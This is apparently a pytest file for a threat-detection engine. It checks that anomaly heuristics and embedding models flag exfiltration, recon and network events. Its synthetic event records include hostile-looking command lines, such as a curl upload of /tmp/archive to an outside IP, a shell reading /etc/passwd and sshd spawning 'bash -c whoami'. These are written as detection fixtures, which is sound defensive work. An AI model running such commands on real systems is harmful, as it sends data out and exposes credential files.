import json
from pathlib import Path

from engine.anomaly.heuristic import HeuristicAnomalyProvider
from engine.anomaly.multi_family import MultiFamilyAnomalyProvider
from engine.anomaly.phase2_corpus import Phase2CorpusRow, iter_phase2_corpus_rows
from engine.anomaly.phase2_embedding import save_phase2_embedding_model, train_phase2_embedding_model
from engine.anomaly.phase2_online import Phase2EmbeddingAnomalyProvider
from engine.anomaly.types import AnomalyResult
from engine.core.matcher import TTPMatch
from engine.io.events import Event
from engine.rules.schema import RuleSet
from engine.stream.runner import StreamingEngine


def test_magic_stub_synthetic_match_is_merged_and_registered(monkeypatch):
    monkeypatch.setenv("HOLMES_MAGIC_ENABLE", "1")
    monkeypatch.setenv("HOLMES_MAGIC_MODE", "stub")
    monkeypatch.setenv("HOLMES_MAGIC_STUB_RULE_ID", "MAGIC_ANOMALOUS_PROCESS_EXEC")
    engine = StreamingEngine(ruleset=RuleSet(rules=[]))

    engine.process_event(
        Event(
            event_id="e1",
            ts="2025-01-10T00:00:00Z",
            event_type="proc_to_file",
            subject="proc:p1",
            object="file:f1",
            raw={"holmes_magic_stub": True},
        )
    )

    assert engine.stats.raw_matches == 1
    assert len(engine.matches) == 1
    assert engine.matches[0].rule_id == "MAGIC_ANOMALOUS_PROCESS_EXEC"
    assert engine.matches[0].metadata.get("synthetic") is True
    metrics = engine._build_performance_metrics()  # noqa: SLF001
    assert metrics["magic_enabled"] == 1
    assert metrics["magic_synthetic_match_total"] == 1


def test_magic_family_dedup_object_only_collapses_repeated_targets(monkeypatch):
    fixture_path = Path(__file__).resolve().parent / "fixtures" / "magic" / "scenario_m1000_repeated_targets.json"
    fixture = json.loads(fixture_path.read_text(encoding="utf-8"))
    for key, value in fixture["env"].items():
        monkeypatch.setenv(key, value)
    engine = StreamingEngine(ruleset=RuleSet(rules=[]))
    results = [AnomalyResult(**payload) for payload in fixture["results"]]
    event = Event(**fixture["event"])

    emitted = [result for result in results if engine._should_emit_synthetic_result(result, event=event)]  # noqa: SLF001

    assert len(emitted) == len(fixture["expected"]["emitted_rule_ids"])
    assert sorted(result.synthetic_rule_id for result in emitted) == fixture["expected"]["emitted_rule_ids"]
    metrics = engine._build_performance_metrics()  # noqa: SLF001
    assert metrics["magic_synthetic_match_dedup_total"] == fixture["expected"]["dedup_total"]


def test_magic_heuristic_detects_external_transfer():
    provider = HeuristicAnomalyProvider()
    results = provider.generate(
        event=Event(
            event_id="e-exfil",
            ts="2025-01-10T00:00:01Z",
            event_type="proc_to_ip",
            subject="proc:curl",
            object="ip:8.8.8.8",
            bytes_transferred=150000,
            raw={
                "Image": "/usr/bin/curl",
                "CommandLine": "curl -T /tmp/archive http://8.8.8.8/upload",
                "DestinationIp": "8.8.8.8",
            },
        ),
        node_info={},
    )
    assert any(row.synthetic_rule_id == "MAGIC_ANOMALOUS_EXFIL_PATH" for row in results)
    match = next(row for row in results if row.synthetic_rule_id == "MAGIC_ANOMALOUS_EXFIL_PATH")
    assert match.metadata.get("heuristic") == "burst_external_transfer"
    assert match.stage == "Exfiltration"


def test_magic_heuristic_detects_sendmsg_exfil_chunk():
    provider = HeuristicAnomalyProvider()
    results = provider.generate(
        event=Event(
            event_id="e-sendmsg",
            ts="2025-01-10T00:00:01Z",
            event_type="event_sendmsg",
            subject="proc:p1",
            object="ip:83.222.15.109",
            bytes_transferred=1475,
            raw={"size": 1475},
        ),
        node_info={},
    )
    match = next(row for row in results if row.synthetic_rule_id == "MAGIC_ANOMALOUS_EXFIL_PATH")
    assert match.metadata.get("heuristic") == "external_transfer"
    assert match.stage == "Internal Recon"


def test_magic_heuristic_downstages_low_confidence_transfer_to_internal_recon():
    provider = HeuristicAnomalyProvider()
    results = provider.generate(
        event=Event(
            event_id="e-transfer-low",
            ts="2025-01-10T00:00:01Z",
            event_type="proc_to_ip",
            subject="proc:curl",
            object="ip:8.8.8.8",
            bytes_transferred=4096,
            raw={
                "Image": "/usr/bin/curl",
                "CommandLine": "curl http://8.8.8.8/ping",
                "DestinationIp": "8.8.8.8",
            },
        ),
        node_info={},
    )
    assert not any(row.synthetic_rule_id == "MAGIC_ANOMALOUS_EXFIL_PATH" for row in results)
    assert any(row.synthetic_rule_id == "MAGIC_ANOMALOUS_NETWORK_PATH" for row in results)


def test_magic_heuristic_ignores_multicast_sendmsg():
    provider = HeuristicAnomalyProvider()
    results = provider.generate(
        event=Event(
            event_id="e-mdns",
            ts="2025-01-10T00:00:01Z",
            event_type="event_sendmsg",
            subject="proc:p1",
            object="ip:224.0.0.251",
            bytes_transferred=1475,
            raw={"size": 1475},
        ),
        node_info={},
    )
    assert not any(row.synthetic_rule_id == "MAGIC_ANOMALOUS_EXFIL_PATH" for row in results)


def test_phase2_embedding_provider_accepts_exfil_candidate(tmp_path, monkeypatch):
    rows = [
        Phase2CorpusRow(
            match_id="m1",
            baseline_key="burst_external_transfer|exfiltration|transfer|curl",
            heuristic="burst_external_transfer",
            magic_family="exfil",
            synthetic_rule_id="MAGIC_ANOMALOUS_EXFIL_PATH",
            stage="Exfiltration",
            severity=7.2,
            anomaly_score=1.8,
            feature_vector=[0.2, 0.1, 0.1, 1.0, 1.0, 0.1, 0.9],
            event_ids=["e1"],
            entities=["proc:curl", "ip:8.8.8.8"],
        ),
        Phase2CorpusRow(
            match_id="m2",
            baseline_key="burst_external_transfer|exfiltration|transfer|curl",
            heuristic="burst_external_transfer",
            magic_family="exfil",
            synthetic_rule_id="MAGIC_ANOMALOUS_EXFIL_PATH",
            stage="Exfiltration",
            severity=7.0,
            anomaly_score=1.7,
            feature_vector=[0.22, 0.1, 0.1, 1.0, 0.95, 0.1, 0.88],
            event_ids=["e2"],
            entities=["proc:curl", "ip:1.1.1.1"],
        ),
    ]
    model = train_phase2_embedding_model(rows, projection_dim=4)
    path = tmp_path / "phase2_model_exfil.json"
    warmstart = tmp_path / "warmstart_exfil.jsonl"
    save_phase2_embedding_model(model, path)
    warmstart.write_text(
        json.dumps(
            {
                "baseline_key": "burst_external_transfer|exfiltration|transfer|curl",
                "feature_vector": [0.2, 0.1, 0.1, 1.0, 1.0, 0.1, 0.9],
            }
        )
        + "\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MODEL_JSON", str(path))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_WARMSTART_JSONL", str(warmstart))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE", "0.1")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE_BY_FAMILY", "exfil=0.1")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_SCORE_SCALE_BY_FAMILY", "exfil=1.5")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_SEVERITY_SCALE_BY_FAMILY", "exfil=1.1")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_SCORE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_DISTANCE", "0.0")

    provider = Phase2EmbeddingAnomalyProvider(graph=StreamingEngine(ruleset=RuleSet(rules=[])).graph)
    results = provider.generate(
        event=Event(
            event_id="e-exfil",
            ts="2025-01-10T00:00:01Z",
            event_type="proc_to_ip",
            subject="proc:curl",
            object="ip:8.8.8.8",
            bytes_transferred=150000,
            raw={
                "Image": "/usr/bin/curl",
                "CommandLine": "curl -T /tmp/archive http://8.8.8.8/upload",
                "DestinationIp": "8.8.8.8",
            },
        ),
        node_info={},
    )
    match = next(r for r in results if r.metadata.get("magic_family") == "exfil")
    assert match.metadata["phase2_model_version"] == "phase2-centroid-v1"
    assert match.metadata["phase2_min_normalized_distance"] == 0.1
    assert match.metadata["phase2_score_scale"] == 1.5
    assert match.metadata["phase2_severity_scale"] == 1.1
    assert match.anomaly_score > 1.8


def test_phase2_embedding_provider_accepts_downstaged_exfil_with_exfil_warmstart(tmp_path, monkeypatch):
    rows = [
        Phase2CorpusRow(
            match_id="m1",
            baseline_key="external_transfer|exfiltration|transfer|curl",
            heuristic="external_transfer",
            magic_family="exfil",
            synthetic_rule_id="MAGIC_ANOMALOUS_EXFIL_PATH",
            stage="Exfiltration",
            severity=7.0,
            anomaly_score=1.7,
            feature_vector=[0.2, 0.1, 0.1, 1.0, 0.2, 0.1, 0.85],
            event_ids=["e1"],
            entities=["proc:curl", "ip:8.8.8.8"],
        ),
    ]
    model = train_phase2_embedding_model(rows, projection_dim=4)
    path = tmp_path / "phase2_model_exfil_alias.json"
    warmstart = tmp_path / "warmstart_exfil_alias.jsonl"
    save_phase2_embedding_model(model, path)
    warmstart.write_text(
        json.dumps(
            {
                "baseline_key": "external_transfer|exfiltration|transfer|curl",
                "feature_vector": [0.2, 0.1, 0.1, 1.0, 0.2, 0.1, 0.85],
            }
        )
        + "\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MODEL_JSON", str(path))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_WARMSTART_JSONL", str(warmstart))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE_BY_FAMILY", "exfil=0.0")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_BYPASS_FAMILIES", "")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_SCORE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_DISTANCE", "0.0")

    provider = Phase2EmbeddingAnomalyProvider(graph=StreamingEngine(ruleset=RuleSet(rules=[])).graph)
    results = provider.generate(
        event=Event(
            event_id="e-sendmsg-downstaged",
            ts="2025-01-10T00:00:01Z",
            event_type="event_sendmsg",
            subject="proc:curl",
            object="ip:8.8.8.8",
            bytes_transferred=2048,
            raw={
                "Image": "/usr/bin/curl",
                "CommandLine": "curl http://8.8.8.8/ping",
                "DestinationIp": "8.8.8.8",
            },
        ),
        node_info={},
    )
    match = next(r for r in results if r.metadata.get("magic_family") == "exfil")
    assert match.stage == "Internal Recon"
    assert match.metadata["local_subgraph_baseline_key"].startswith("external_transfer|exfiltration|")


def test_phase2_embedding_provider_respects_warmstart_key_gate(tmp_path, monkeypatch):
    rows = [
        Phase2CorpusRow(
            match_id="m1",
            baseline_key="burst_external_transfer|exfiltration|transfer|curl",
            heuristic="burst_external_transfer",
            magic_family="exfil",
            synthetic_rule_id="MAGIC_ANOMALOUS_EXFIL_PATH",
            stage="Exfiltration",
            severity=7.2,
            anomaly_score=1.8,
            feature_vector=[0.2, 0.1, 0.1, 1.0, 1.0, 0.1, 0.9],
            event_ids=["e1"],
            entities=["proc:curl", "ip:8.8.8.8"],
        ),
    ]
    model = train_phase2_embedding_model(rows, projection_dim=4)
    path = tmp_path / "phase2_model_exfil.json"
    warmstart = tmp_path / "warmstart.jsonl"
    save_phase2_embedding_model(model, path)
    warmstart.write_text(
        json.dumps(
            {
                "baseline_key": "rare_external_connect|establish_foothold|service|sshd",
                "feature_vector": [0.1, 0.1, 0.1, 0.1, 0.1, 0.1, 0.1],
            }
        )
        + "\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MODEL_JSON", str(path))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_WARMSTART_JSONL", str(warmstart))
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_WARMSTART_STRICT_KEYS", "1")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE", "0.1")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE_BY_FAMILY", "exfil=0.1")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_SCORE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_DISTANCE", "0.0")

    provider = Phase2EmbeddingAnomalyProvider(graph=StreamingEngine(ruleset=RuleSet(rules=[])).graph)
    results = provider.generate(
        event=Event(
            event_id="e-exfil",
            ts="2025-01-10T00:00:01Z",
            event_type="proc_to_ip",
            subject="proc:curl",
            object="ip:8.8.8.8",
            bytes_transferred=150000,
            raw={
                "Image": "/usr/bin/curl",
                "CommandLine": "curl -T /tmp/archive http://8.8.8.8/upload",
                "DestinationIp": "8.8.8.8",
            },
        ),
        node_info={},
    )
    assert results == []


def test_phase2_embedding_provider_respects_global_family_cap(tmp_path, monkeypatch):
    rows = [
        Phase2CorpusRow(
            match_id="m1",
            baseline_key="generic_sensitive_file_access|internal_recon|script|sh",
            heuristic="generic_sensitive_file_access",
            magic_family="recon",
            synthetic_rule_id="MAGIC_ANOMALOUS_PROCESS_EXEC",
            stage="Internal Recon",
            severity=6.2,
            anomaly_score=1.25,
            feature_vector=[0.1, 0.1, 1.0, 0.1, 0.55, 0.08, 0.7],
            event_ids=["e1"],
            entities=["proc:sh", "file:/tmp/a"],
        ),
        Phase2CorpusRow(
            match_id="m2",
            baseline_key="generic_sensitive_file_access|internal_recon|script|sh",
            heuristic="generic_sensitive_file_access",
            magic_family="recon",
            synthetic_rule_id="MAGIC_ANOMALOUS_PROCESS_EXEC",
            stage="Internal Recon",
            severity=6.1,
            anomaly_score=1.2,
            feature_vector=[0.1, 0.1, 1.0, 0.1, 0.5, 0.08, 0.68],
            event_ids=["e2"],
            entities=["proc:sh", "file:/tmp/b"],
        ),
    ]
    model = train_phase2_embedding_model(rows, projection_dim=4)
    path = tmp_path / "phase2_model_recon.json"
    warmstart = tmp_path / "warmstart_recon.jsonl"
    save_phase2_embedding_model(model, path)
    warmstart.write_text(
        json.dumps(
            {
                "baseline_key": "generic_sensitive_file_access|internal_recon|script|sh",
                "feature_vector": [0.1, 0.1, 1.0, 0.1, 0.55, 0.08, 0.7],
            }
        )
        + "\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MODEL_JSON", str(path))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_WARMSTART_JSONL", str(warmstart))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE_BY_FAMILY", "recon=0.0")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MAX_MATCHES_BY_FAMILY", "recon=1")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_SCORE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_DISTANCE", "0.0")

    provider = Phase2EmbeddingAnomalyProvider(graph=StreamingEngine(ruleset=RuleSet(rules=[])).graph)
    event = Event(
        event_id="e-recon",
        ts="2025-01-10T00:00:01Z",
        event_type="proc_to_file",
        subject="proc:sh",
        object="file:/etc/passwd",
        raw={"Image": "/bin/sh"},
    )
    first = provider.generate(event=event, node_info={})
    second = provider.generate(event=event, node_info={})
    assert len([row for row in first if row.metadata.get("magic_family") == "recon"]) == 1
    assert len([row for row in second if row.metadata.get("magic_family") == "recon"]) == 0


def test_phase2_embedding_provider_include_families_filters_results(tmp_path, monkeypatch):
    rows = [
        Phase2CorpusRow(
            match_id="m1",
            baseline_key="rare_external_connect|establish_foothold|network|proc_guid",
            heuristic="rare_external_connect",
            magic_family="network",
            synthetic_rule_id="MAGIC_ANOMALOUS_NETWORK_PATH",
            stage="Establish Foothold",
            severity=7.0,
            anomaly_score=1.1,
            feature_vector=[0.1, 0.1, 0.1, 1.0, 0.001, 0.1, 0.6],
            event_ids=["e1"],
            entities=["proc_guid:1", "ip:8.8.8.8"],
        ),
        Phase2CorpusRow(
            match_id="m2",
            baseline_key="generic_sensitive_file_access|internal_recon|script|sh",
            heuristic="generic_sensitive_file_access",
            magic_family="recon",
            synthetic_rule_id="MAGIC_ANOMALOUS_PROCESS_EXEC",
            stage="Internal Recon",
            severity=6.2,
            anomaly_score=1.25,
            feature_vector=[0.1, 0.1, 1.0, 0.1, 0.55, 0.08, 0.7],
            event_ids=["e2"],
            entities=["proc:sh", "file:/tmp/a"],
        ),
    ]
    model = train_phase2_embedding_model(rows, projection_dim=4)
    path = tmp_path / "phase2_model_include.json"
    warmstart = tmp_path / "warmstart_include.jsonl"
    save_phase2_embedding_model(model, path)
    warmstart.write_text(
        "\n".join(
            [
                json.dumps(
                    {
                        "baseline_key": "rare_external_connect|establish_foothold|network|proc_guid",
                        "feature_vector": [0.1, 0.1, 0.1, 1.0, 0.001, 0.1, 0.6],
                    }
                ),
                json.dumps(
                    {
                        "baseline_key": "generic_sensitive_file_access|internal_recon|script|sh",
                        "feature_vector": [0.1, 0.1, 1.0, 0.1, 0.55, 0.08, 0.7],
                    }
                ),
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MODEL_JSON", str(path))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_WARMSTART_JSONL", str(warmstart))
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_INCLUDE_FAMILIES", "network")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_MIN_NORMALIZED_DISTANCE_BY_FAMILY", "network=0.0,recon=0.0")
    monkeypatch.setenv("HOLMES_MAGIC_PHASE2_BYPASS_FAMILIES", "network")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_SCORE", "0.0")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_MIN_DISTANCE", "0.0")

    provider = Phase2EmbeddingAnomalyProvider(graph=StreamingEngine(ruleset=RuleSet(rules=[])).graph)

    network_results = provider.generate(
        event=Event(
            event_id="e-net",
            ts="2025-01-10T00:00:01Z",
            event_type="proc_to_ip",
            subject="proc:sshd",
            object="ip:8.8.8.8",
            raw={"Image": "/usr/sbin/sshd", "DestinationIp": "8.8.8.8"},
        ),
        node_info={"subject_uuid": "proc_guid:1", "remote_ip": "8.8.8.8", "remote_port": 443},
    )
    recon_results = provider.generate(
        event=Event(
            event_id="e-recon2",
            ts="2025-01-10T00:00:01Z",
            event_type="proc_to_file",
            subject="proc:sh",
            object="file:/etc/passwd",
            raw={"Image": "/bin/sh"},
        ),
        node_info={},
    )
    assert {row.metadata.get("magic_family") for row in network_results} == {"network"}
    assert recon_results == []


def test_magic_operational_focus_profile_uses_balanced_defaults(tmp_path, monkeypatch):
    warmstart = tmp_path / "warmstart.jsonl"
    warmstart.write_text("", encoding="utf-8")
    monkeypatch.setenv("HOLMES_MAGIC_ENABLE", "1")
    monkeypatch.setenv("HOLMES_MAGIC_MODE", "multi_family")
    monkeypatch.setenv("HOLMES_MAGIC_MULTI_FAMILY_PROFILE", "operational_focus")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_WARMSTART_JSONL", str(warmstart))
    engine = StreamingEngine(ruleset=RuleSet(rules=[]))
    provider = engine.anomaly_provider
    assert provider is not None
    assert set(provider.providers) == {"recon", "service", "network", "credential", "exfil"}
    assert provider.family_max_matches == {"recon": 4, "service": 4, "network": 8, "credential": 4, "exfil": 2}
    assert provider.family_severity_scale["exfil"] == 1.05
    assert provider.family_score_scale["exfil"] == 1.0


def test_streaming_engine_operational_focus_builds_multi_family(tmp_path, monkeypatch):
    warmstart = tmp_path / "warmstart.jsonl"
    warmstart.write_text("", encoding="utf-8")
    monkeypatch.setenv("HOLMES_MAGIC_ENABLE", "1")
    monkeypatch.setenv("HOLMES_MAGIC_MODE", "operational_focus")
    monkeypatch.setenv("HOLMES_MAGIC_LOCAL_SUBGRAPH_WARMSTART_JSONL", str(warmstart))
    engine = StreamingEngine(ruleset=RuleSet(rules=[]))
    assert isinstance(engine.anomaly_provider, MultiFamilyAnomalyProvider)


def test_magic_multi_family_preserves_heuristic_family_labels(tmp_path, monkeypatch):
    warmstart = tmp_path / "warmstart.jsonl"
    warmstart.write_text("", encoding="utf-8")
    monkeypatch.setenv("HOLMES_MAGIC_MULTI_FAMILY_PROFILE", "operational_focus")
    monkeypatch.setenv(
        "HOLMES_MAGIC_MULTI_FAMILY_WARMSTARTS",
        ",".join(
            [
                f"recon={warmstart}",
                f"service={warmstart}",
                f"network={warmstart}",
                f"credential={warmstart}",
                f"exfil={warmstart}",
            ]
        ),
    )
    provider = MultiFamilyAnomalyProvider(graph=StreamingEngine(ruleset=RuleSet(rules=[])).graph)

    service_results = provider.generate(
        event=Event(
            event_id="e-service",
            ts="2025-01-10T00:00:01Z",
            event_type="process_creation",
            subject="proc:sshd",
            object="proc:bash",
            raw={"Image": "/usr/sbin/sshd", "CommandLine": "/bin/bash -c whoami"},
        ),
        node_info={},
    )
    assert {row.metadata.get("magic_family") for row in service_results} == {"service"}

    exfil_results = provider.generate(
        event=Event(
            event_id="e-exfil-family",
            ts="2025-01-10T00:00:01Z",
            event_type="event_sendmsg",
            subject="proc:p1",
            object="ip:83.222.15.109",
            bytes_transferred=1475,
            raw={"size": 1475},
        ),
        node_info={},
    )
    assert {row.metadata.get("magic_family") for row in exfil_results} == {"exfil"}


def test_phase2_corpus_infers_family_from_heuristic_when_missing():
    rows = list(
        iter_phase2_corpus_rows(
            [
                {
                    "match_id": "m1",
                    "rule_id": "MAGIC_ANOMALOUS_EXFIL_PATH",
                    "metadata": {
                        "heuristic": "external_transfer",
                        "local_subgraph_baseline_key": "external_transfer|exfiltration|transfer|firefox",
                        "local_subgraph_feature_vector": [0.1, 0.1, 0.1, 1.0, 0.014, 0.1, 0.8],
                    },
                    "event_ids": ["e1"],
                    "entities": ["proc:p1", "ip:83.222.15.109"],
                }
            ]
        )
    )
    assert len(rows) == 1
    assert rows[0].magic_family == "exfil"


def test_magic_scenario_score_bonus_promotes_exfil_component(monkeypatch):
    monkeypatch.setenv("HOLMES_MAGIC_SCENARIO_SCORE_BONUS_BY_FAMILY", "exfil=25.0")
    engine = StreamingEngine(ruleset=RuleSet(rules=[]))
    engine.match_by_id = {
        "m1": TTPMatch(match_id="m1", rule_id="MAGIC_ANOMALOUS_EXFIL_PATH", metadata={"magic_family": "exfil"}),
        "m2": TTPMatch(match_id="m2", rule_id="RULE_A", metadata={}),
        "m3": TTPMatch(match_id="m3", rule_id="RULE_B", metadata={}),
    }
    scenarios = [
        {"scenario_id": "scenario-a", "score": 90.0, "match_ids": ["m2"]},
        {"scenario_id": "scenario-b", "score": 80.0, "match_ids": ["m1", "m3"]},
    ]
    boosted = engine._apply_magic_scenario_score_bonus(scenarios)  # noqa: SLF001
    assert boosted[0]["scenario_id"] == "scenario-b"
    assert boosted[0]["score"] == 105.0
    assert boosted[0]["magic_scenario_bonus"] == 25.0
    assert boosted[0]["magic_scenario_bonus_families"] == ["exfil"]


def test_magic_aux_alert_captures_exfil_scenario(tmp_path, monkeypatch):
    monkeypatch.setenv("HOLMES_MAGIC_AUX_INCLUDE_FAMILIES", "exfil")
    monkeypatch.setenv("HOLMES_MAGIC_AUX_TOP_K", "5")
    monkeypatch.setenv("HOLMES_MAGIC_AUX_ALERT_THRESHOLD", "0.0")
    alerts_path = tmp_path / "alerts.jsonl"
    engine = StreamingEngine(ruleset=RuleSet(rules=[]), alerts_path=alerts_path)
    engine.match_by_id = {
        "m1": TTPMatch(
            match_id="m1",
            rule_id="MAGIC_ANOMALOUS_EXFIL_PATH",
            event_ids=["e1"],
            entities=["proc:p1", "ip:8.8.8.8"],
            metadata={"magic_family": "exfil", "event_ts": "2025-01-10T00:00:00Z"},
        )
    }
    engine._update_aux_alerts([{"scenario_id": "scenario-x", "score": 12.0, "match_ids": ["m1"]}])  # noqa: SLF001
    assert len(engine.aux_alerts) == 1
    assert engine.aux_alerts[0].alert_id == "magic-aux-alert-1"
    assert engine.aux_alerts_path is not None and engine.aux_alerts_path.exists()
    lines = [line for line in engine.aux_alerts_path.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert len(lines) == 1
